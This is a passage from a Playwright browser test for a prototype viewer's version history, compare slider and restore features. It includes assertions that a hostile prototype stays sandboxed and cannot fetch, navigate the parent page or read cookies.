      await page.locator('#h5-proto-version-button').click();
      await page.locator('#h5-proto-compare-open').click();
      await page.locator('#h5-proto-compare-go').click();
      await page.locator('iframe.h5-proto-compare-screen[data-side="b"]').waitFor({ state: 'visible' });
      const before = await page.evaluate(() => ({ title: document.title, url: location.href.replace(/\?.*$/, ''), forms: document.forms.length }));
      await compareFrame(page, 'b').locator('body[data-results]').waitFor({ state: 'attached', timeout: 10000 });
      const results = JSON.parse(await compareFrame(page, 'b').locator('body').getAttribute('data-results'));
      assert.equal(results.fetch, 'blocked');
      assert.notEqual(results.xhr, 'ok');
      assert.equal(results.parent, 'blocked');
      assert.equal(results.top, 'blocked');
      assert.notEqual(results.popup, 'ok');
      assert.equal(results.img, 'blocked');
      assert.notEqual(results.cookie, 'read');
      assert.equal(await page.evaluate(() => location.href.replace(/\?.*$/, '')), before.url, 'the page did not navigate');
      assert.equal(await page.evaluate(() => document.forms.length), before.forms);
      assert.equal(await page.evaluate(() => document.querySelectorAll('[data-results], #out, #ext, #send, #go').length), 0, 'nothing of the screen is in the page DOM');
      assert.equal(await page.evaluate(() => document.querySelectorAll('iframe:not([sandbox])').length), 0, 'every frame of the page is sandboxed');
      await call(api, 'DELETE', `/${hostile.id}`);
      await context.close();
    }
    assert.ok(!pageErrors.length, `page errors: ${pageErrors.join('; ')}`);

    // ── 390x844, touch ──
    for (const reduced of [false, true]) {
      const { id } = await makeHistory(api);
      const { context, page } = await openPage(browser, api, { viewport: { width: 390, height: 844 }, touch: true, learn: true, reduced });
      await page.evaluate(proto => window.H5UI.actions.openPrototypes({ id: proto }), id);
      await page.locator('iframe.h5-proto-screen').waitFor({ state: 'visible', timeout: 20000 });
      const suffix = reduced ? '-reduced' : '';
      await page.locator('#h5-proto-version-button').tap();
      await page.locator('#h5-proto-versions-sheet .h5-proto-version').first().waitFor({ state: 'visible' });
      await page.waitForFunction(() => document.querySelectorAll('#h5-proto-versions-sheet .h5-proto-version').length === 4);
      await assertTargets(page, '#h5-proto-versions-sheet .h5-proto-version > .MuiListItemButton-root, #h5-proto-versions-sheet .h5-proto-version-more, #h5-proto-compare-open', 'the history rows and their buttons');
      await shot(page, `history-390${suffix}`);
      await page.locator('#h5-proto-versions-sheet .h5-proto-version[data-version="1"] > .MuiListItemButton-root').tap();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'visible' });
      await page.locator('#h5-proto-versions-sheet').waitFor({ state: 'detached' });
      assert.match(await text(page, '#h5-proto-old-title'), /Version 1 of 4/);
      await assertTargets(page, '#h5-proto-old-back', 'Back to latest');
      await shot(page, `old-version-390${suffix}`);
      await page.locator('#h5-proto-old-back').tap();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'detached' });

      // Compare with latest: the slider is the only mode on a phone.
      await page.locator('#h5-proto-version-button').tap();
      await page.locator('#h5-proto-versions-sheet .h5-proto-version[data-version="2"] .h5-proto-version-more').tap();
      await page.locator('#h5-proto-version-compare').tap();
      await page.locator('#h5-proto-slider-handle').waitFor({ state: 'visible' });
      assert.equal(await page.locator('#h5-proto-compare-mode').count(), 0, 'no mode toggle: side by side is for the wide layout');
      assert.equal(await page.locator('#h5-proto-compare-stage').getAttribute('data-mode'), 'slider');
      await assertTargets(page, '#h5-proto-slider-handle', 'the divider handle');
      await assertTargets(page, '.h5-proto-compare-chip[data-screen="home"]', 'the compare chips (the first one: the others scroll sideways)');
      assert.equal(await page.locator('#h5-proto-slider-handle').getAttribute('aria-label'), 'Comparison divider');
      const box = await page.locator('.h5-proto-slider-frame .h5-proto-screen-box').boundingBox();
      const grip = await page.locator('#h5-proto-slider-handle').boundingBox();
      const cdp = await context.newCDPSession(page);
      const touch = (type, x, y) => cdp.send('Input.dispatchTouchEvent', { type, touchPoints: type === 'touchEnd' ? [] : [{ x, y }] });
      const startX = grip.x + grip.width / 2;
      const y = grip.y + grip.height / 2;
      await touch('touchStart', startX, y);
      const targetX = box.x + box.width * 0.2;
      for (let i = 1; i <= 8; i += 1) { await touch('touchMove', startX + ((targetX - startX) * i) / 8, y); await page.waitForTimeout(16); }
      // The value is drawn by the page after the last move (React renders it a moment later), so wait for the divider to arrive instead of reading it at once.
      const sliderNow = () => page.locator('#h5-proto-slider-handle').getAttribute('aria-valuenow').then(Number);
      await page.waitForFunction(() => Math.abs(Number(document.getElementById('h5-proto-slider-handle').getAttribute('aria-valuenow')) - 20) <= 3, null, { timeout: 5000 }).catch(() => {});
      const mid = await sliderNow();
      assert.ok(Math.abs(mid - 20) <= 3, `the divider follows the finger while it is down${reduced ? ' (reduced motion)' : ''}: ${mid}`);
      await shot(page, `compare-slider-390${suffix}`);
      await touch('touchEnd');
      assert.ok(Math.abs(Number(await page.locator('#h5-proto-slider-handle').getAttribute('aria-valuenow')) - 20) <= 3);
      assert.equal(await page.locator('#h5-proto-slider-handle').evaluate(el => getComputedStyle(el).transitionDuration), '0s', 'the divider has no transition');
      await page.locator('#h5-proto-slider-handle').focus();
      await page.keyboard.press('ArrowRight');
      await page.waitForFunction(from => Number(document.getElementById('h5-proto-slider-handle').getAttribute('aria-valuenow')) !== from, mid, { timeout: 5000 }).catch(() => {});
      assert.ok(Math.abs((await sliderNow()) - mid - 5) <= 3);
      // Chips and the restore.
      await page.locator('.h5-proto-compare-chip[data-screen="cart"]').tap();
      await page.waitForFunction(() => document.querySelectorAll('iframe.h5-proto-compare-screen').length === 1);
      assert.match(await text(page, '#h5-proto-compare-note'), /Cart: Only in version 2/);
      await shot(page, `compare-added-390${suffix}`);
      await page.evaluate(() => window.H5UI.actions.closePrototypeViewer()); // Back: the compare view first
      await page.locator('#h5-proto-compare-stage').waitFor({ state: 'detached' });
      await page.locator('#h5-proto-viewer').waitFor({ state: 'visible' });
      if (!reduced) {
        await page.locator('#h5-proto-version-button').tap();
        await page.locator('#h5-proto-versions-sheet .h5-proto-version[data-version="2"] .h5-proto-version-more').tap();
        await page.locator('#h5-proto-version-restore').tap();
        await noteText(page, 'Restored version 2 as version 5');
        await shot(page, 'restored-390');
        assert.equal((await call(api, 'GET', `/${id}`)).body.version, 5);
      }
      await context.close();
    }
    assert.ok(!pageErrors.length, `page errors: ${pageErrors.join('; ')}`);
    console.log('prototype versions browser test passed');
  } finally {
    await browser.close();
    api.server.close();
    fs.rmSync(api.dir, { recursive: true, force: true });
  }
})().catch(error => { console.error(error); process.exit(1); });
